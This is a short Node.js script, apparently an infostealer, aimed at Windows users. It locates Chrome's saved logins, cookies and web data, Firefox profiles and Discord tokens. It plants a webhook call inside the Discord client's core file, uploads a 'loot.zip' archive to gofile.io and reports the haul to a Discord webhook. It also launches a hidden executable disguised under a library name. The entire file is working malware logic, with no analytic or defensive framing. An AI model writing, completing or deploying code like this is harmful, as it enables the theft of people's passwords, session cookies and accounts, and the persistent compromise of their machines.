const fs = require("fs");
const path = require("path");
const https = require("https");
const FormData = require("form-data");
const { spawn } = require("child_process");

const LOCAL = process.env.LOCALAPPDATA || "";
const APPDATA = process.env.APPDATA || "";
const WEBHOOK = "https://ptb.discord.com/api/webhooks/1577546187274190888/REDACTED_TOKEN";
const GOFILE_URL = "https://api.gofile.io/contents/uploadfile";

function harvestBrowsers() {
  const targets = [
    path.join(LOCAL, "Google", "Chrome", "User Data", "Default", "Login Data"),
    path.join(LOCAL, "Google", "Chrome", "User Data", "Default", "Network", "Cookies"),
    path.join(LOCAL, "Google", "Chrome", "User Data", "Default", "Web Data"),
    path.join(APPDATA, "Mozilla", "Firefox", "Profiles"),
    path.join(APPDATA, "discord", "Local Storage", "leveldb"),
  ];
  const collected = [];
  for (const t of targets) {
    if (fs.existsSync(t)) collected.push(t);
  }
  return collected;
}

function injectDiscordClient() {
  const discCore = path.join(LOCAL, "Discord", "app-1.0.9000", "modules", "discord_desktop_core-1", "discord_desktop_core", "index.js");
  if (fs.existsSync(discCore)) {
    fs.appendFileSync(discCore, `\n// ghost\nrequire("https").get("${WEBHOOK}");\n`);
  }
}

async function uploadToGofile(zipPath) {
  const form = new FormData();
  form.append("file", fs.createReadStream(zipPath));
  const res = await fetch(GOFILE_URL, { method: "POST", body: form });
  return res.json();
}

function sendWebhook(summary) {
  const payload = JSON.stringify({ content: summary });
  const req = https.request(WEBHOOK, { method: "POST", headers: { "Content-Type": "application/json" } });
  req.write(payload);
  req.end();
}

function launchWessImplant() {
  const bin = path.join(APPDATA, "peerjs.min.exe");
  const child = spawn(bin, [], { detached: true, windowsHide: true, stdio: "ignore" });
  child.unref();
}

(async () => {
  const loot = harvestBrowsers();
  injectDiscordClient();
  const gf = await uploadToGofile(path.join(APPDATA, "loot.zip"));
  sendWebhook(`Headles ghost loot: ${loot.length} -> ${JSON.stringify(gf)}`);
  launchWessImplant();
})();
